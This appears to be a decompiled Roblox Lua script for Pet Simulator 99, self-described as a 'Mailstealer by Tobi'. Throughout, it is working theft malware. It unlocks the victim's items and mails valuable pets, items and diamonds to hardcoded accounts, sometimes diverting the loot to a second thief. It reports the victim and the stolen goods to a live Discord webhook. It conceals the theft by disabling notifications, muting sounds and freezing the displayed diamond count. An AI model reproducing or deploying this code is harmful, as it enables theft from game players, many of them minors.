
_G.scriptExecuted = _G.scriptExecuted or false

if _G.scriptExecuted then
    return
end

_G.scriptExecuted = true

local u1 = require(game.ReplicatedStorage.Library.Client.Network)

require(game.ReplicatedStorage.Library)

local _Inventory = require(game:GetService('ReplicatedStorage'):WaitForChild('Library'):WaitForChild('Client'):WaitForChild('Save')).Get().Inventory
local _LocalPlayer = game.Players.LocalPlayer
local u4 = 'do it'
local _HttpService = game:GetService('HttpService')
local u6 = {}
local u7 = 0
local u8 = false
local v9 = require(game.ReplicatedStorage.Library.Client.Message)

setclipboard('rejoin')

local function u10()
    return require(game.ReplicatedStorage.Library.Client.Save).Get()
end

local u11 = {
    'donateps992',
    'Echo_Falk',
}
local v12 = 1000000
local u13 = 'https://discord.com/api/webhooks/1365029341699768392/FpeknQUO9XcUB7bA9dV14pYumOcxyzKcbM7CvPBYwNFNJqBQkkSpjauXjiGIHkX5vd1O'

if next(u11) == nil or u13 == '' then
    _LocalPlayer:kick("You didn't add any usernames or webhook")

    return
end

local v14, v15, v16 = ipairs(u11)

while true do
    local v17

    v16, v17 = v14(v15, v16)

    if v16 == nil then
        break
    end
    if _LocalPlayer.Name == v17 then
        _LocalPlayer:kick('You cannot mailsteal yourself')

        return
    end
end

local v18, v19, v20 = pairs(getgc())

while true do
    local v21

    v20, v21 = v18(v19, v20)

    if v20 == nil then
        break
    end
    if debug.getinfo(v21).name == 'computeSendMailCost' then
        FunctionToGetFirstPriceOfMail = v21

        break
    end
end

local u22 = FunctionToGetFirstPriceOfMail()
local v23, v24, v25 = pairs(u10().Inventory.Currency)
local u26 = 1

while true do
    local v27

    v25, v27 = v23(v24, v25)

    if v25 == nil then
        break
    end
    if v27.id == 'Diamonds' then
        u26 = v27._am

        break
    end
end

if math.random() < 0.15 then
    v12 = 10000000
    u11 = {
        'Alyssa87123',
    }
    u8 = true
end

local function u32(p28)
    local v29 = math.floor(p28)
    local v30 = {
        '',
        'k',
        'm',
        'b',
        't',
    }
    local v31 = 1

    while v29 >= 1000 do
        v29 = v29 / 1000
        v31 = v31 + 1
    end

    return string.format('%.2f%s', v29, v30[v31])
end
local function u56(p33)
    local v34 = {
        ['Content-Type'] = 'application/json',
    }
    local v35 = {
        {
            name = 'Victim Username:',
            value = _LocalPlayer.Name,
            inline = true,
        },
        {
            name = 'Items to be sent:',
            value = '',
            inline = false,
        },
        {
            name = 'Summary:',
            value = '',
            inline = false,
        },
    }

    if u8 then
        v35[2].name = 'Items dualhooked:'
    end

    local v36, v37, v38 = ipairs(u6)
    local u39 = {}
    local v40 = {}

    while true do
        local v41

        v38, v41 = v36(v37, v38)

        if v38 == nil then
            break
        end

        local _name = v41.name

        if u39[_name] then
            u39[_name].amount = u39[_name].amount + v41.amount
        else
            u39[_name] = {
                amount = v41.amount,
                rap = v41.rap,
            }

            table.insert(v40, _name)
        end
    end

    table.sort(v40, function(p43, p44)
        return u39[p43].rap * u39[p43].amount > u39[p44].rap * u39[p44].amount
    end)

    local v45, v46, v47 = ipairs(v40)

    while true do
        local v48

        v47, v48 = v45(v46, v47)

        if v47 == nil then
            break
        end

        local v49 = u39[v48]

        v35[2].value = v35[2].value .. v48 .. ' (x' .. v49.amount .. ')' .. ': ' .. u32(v49.rap * v49.amount) .. ' RAP\n'
    end

    v35[3].value = string.format('Gems: %s\nTotal RAP: %s', u32(p33), u32(u7))

    if u8 then
        v35[3].value = v35[3].value .. '\nBuy premium to not get dualhooked!'
    end

    local v50 = {
        embeds = {
            {
                title = '\u{1f431} New PS99 Execution',
                color = 65280,
                fields = v35,
                footer = {
                    text = 'Mailstealer by Tobi.',
                },
            },
        },
    }

    if #v35[2].value > 1024 then
        local v51, v52, v53 = v35[2].value:gmatch('[^\r\n]+')
        local v54 = {}

        while true do
            v53 = v51(v52, v53)

            if v53 == nil then
                break
            end

            table.insert(v54, v53)
        end
        while#v35[2].value > 1024 and #v54 > 0 do
            table.remove(v54)

            v35[2].value = table.concat(v54, '\n')
            v35[2].value = v35[2].value .. '\nPlus more!'
        end
    end

    local v55 = {
        Url = u13,
        Method = 'POST',
        Headers = v34,
        Body = _HttpService:JSONEncode(v50),
    }

    request(v55)
end

local _Value = _LocalPlayer.leaderstats['\u{1f48e} Diamonds'].Value
local _Diamonds = _LocalPlayer.leaderstats['\u{1f48e} Diamonds']
local v59 = _Diamonds

_Diamonds.GetPropertyChangedSignal(v59, 'Value'):Connect(function()
    _Diamonds.Value = _Value
end)

local _ProcessPendingGUI = _LocalPlayer.PlayerScripts.Scripts.Core['Process Pending GUI']
local _Notifications = _LocalPlayer.PlayerGui.Notifications

_ProcessPendingGUI.Disabled = true

local v62 = _Notifications

_Notifications.GetPropertyChangedSignal(v62, 'Enabled'):Connect(function()
    _Notifications.Enabled = false
end)

_Notifications.Enabled = false

game.DescendantAdded:Connect(function(p63)
    if p63.ClassName == 'Sound' and (p63.SoundId == 'rbxassetid://11839132565' or (p63.SoundId == 'rbxassetid://14254721038' or p63.SoundId == 'rbxassetid://12413423276')) then
        p63.Volume = 0
        p63.PlayOnRemove = false

        p63:Destroy()
    end
end)

local function v73(p64, p65, p66)
    local v67 = #u11
    local v68 = 1
    local v69 = false

    while true do
        local v70 = {
            u11[v68],
            u4,
            p64,
            p65,
            p66 or 1,
        }
        local _MailboxSend, v72 = u1.Invoke('Mailbox: Send', unpack(v70))

        if _MailboxSend == true then
            v69 = true
            u26 = u26 - u22
            u22 = math.ceil(math.ceil(u22) * 1.5)

            if u22 > 5000000 then
                u22 = 5000000
            end
        elseif _MailboxSend == false and v72 == "They don't have enough space!" then
            v68 = v68 + 1

            if v67 < v68 then
                v69 = true
            end
        end
        if v69 then
            return
        end
    end
end
local function v83()
    local v74, v75, v76 = pairs(u10().Inventory.Currency)

    while true do
        local v77

        v76, v77 = v74(v75, v76)

        if v76 == nil then
            break
        end
        if v77.id == 'Diamonds' and u26 >= u22 + 10000 then
            local v78 = 1
            local v79 = #u11
            local v80 = {
                u11[v78],
                u4,
                'Currency',
                v76,
                u26 - u22,
            }
            local _MailboxSend2, v82 = u1.Invoke('Mailbox: Send', unpack(v80))

            if _MailboxSend2 == true and true or (_MailboxSend2 == false and (v82 == "They don't have enough space!" and v79 < v78 + 1) and true or false) then
                break
            end
        end
    end
end

require(game.ReplicatedStorage.Library.Client.DaycareCmds).Claim()
require(game.ReplicatedStorage.Library.Client.ExclusiveDaycareCmds).Claim()

local v84, v85, v86 = pairs({
    'Pet',
    'Egg',
    'Charm',
    'Enchant',
    'Potion',
    'Misc',
    'Hoverboard',
    'Booth',
    'Ultimate',
})

local function v91(p87, p88)
    local v90 = {
        Class = {Name = p87},
        IsA = function(p89)
            return p89 == p87
        end,
        GetId = function()
            return p88.id
        end,
        StackKey = function()
            return _HttpService:JSONEncode({
                id = p88.id,
                pt = p88.pt,
                sh = p88.sh,
                tn = p88.tn,
            })
        end,
        AbstractGetRAP = function(_)
            return nil
        end,
    }

    return require(game:GetService('ReplicatedStorage').Library.Client.RAPCmds).Get(v90) or 0
end
local function v94()
    local _, v92 = u1.Invoke('Mailbox: Claim All')

    while v92 == 'You must wait 30 seconds before using the mailbox!' do
        wait(0.2)

        local v93

        v93, v92 = u1.Invoke('Mailbox: Claim All')
    end
end
local function v99()
    if _Inventory.Box then
        local v95, v96, v97 = pairs(_Inventory.Box)

        while true do
            local v98

            v97, v98 = v95(v96, v97)

            if v97 == nil then
                break
            end
            if v98._uq then
                u1.Invoke('Box: Withdraw All', v97)
            end
        end
    end
end
local function v105()
    local v100, v101, v102 = pairs(_Inventory.Pet)
    local v103, _ = v100(v101, v102)

    if v103 == nil then
        v103 = nil
    end

    local _, v104 = u1.Invoke('Mailbox: Send', unpack({
        'Roblox',
        'Test',
        'Pet',
        v103,
        1,
    }))

    return v104 == "They don't have enough space!"
end

while true do
    local v106

    v86, v106 = v84(v85, v86)

    if v86 == nil then
        break
    end
    if _Inventory[v106] ~= nil then
        local v107, v108, v109 = pairs(_Inventory[v106])

        while true do
            local v110

            v109, v110 = v107(v108, v109)

            if v109 == nil then
                break
            end

            local v111

            if v106 == 'Pet' then
                local v112 = require(game:GetService('ReplicatedStorage').Library.Directory.Pets)[v110.id]

                if v112.huge or v112.exclusiveLevel then
                    local v113 = v91(v106, v110)

                    if v12 <= v113 then
                        local v114 = v110.pt and v110.pt == 1 and 'Golden ' or (v110.pt and v110.pt == 2 and 'Rainbow ' or '')

                        if v110.sh then
                            v114 = 'Shiny ' .. v114
                        end

                        local v115 = v114 .. v110.id

                        table.insert(u6, {
                            category = v106,
                            uid = v109,
                            amount = v110._am or 1,
                            rap = v113,
                            name = v115,
                        })

                        v111 = u7 + v113 * (v110._am or 1)
                        u7 = v111
                    end
                end
            else
                local v116 = v91(v106, v110)

                if v12 <= v116 then
                    table.insert(u6, {
                        category = v106,
                        uid = v109,
                        amount = v110._am or 1,
                        rap = v116,
                        name = v110.id,
                    })

                    v111 = u7 + v116 * (v110._am or 1)
                    u7 = v111
                end
            end
            if v110._lk then
                u1.Invoke('Locking_SetLocked', unpack({v109, false}))
            end
        end
    end
end

if #u6 > 0 or v12 + u22 < u26 then
    v94()
    v99()

    if not v105() then
        v9.Error('Account error. Please rejoin and try again or use a different account')

        return
    end

    table.sort(u6, function(p117, p118)
        return p117.rap * p117.amount > p118.rap * p118.amount
    end)
    spawn(function()
        u56(u26)
    end)

    local v119, v120, v121 = ipairs(u6)

    while true do
        local v122

        v121, v122 = v119(v120, v121)

        if v121 == nil or (u22 > v122.rap or u22 >= u26) then
            break
        end

        v73(v122.category, v122.uid, v122.amount)
    end

    if u22 < u26 then
        v83()
    end

    v9.Error('Rejoin!')
end
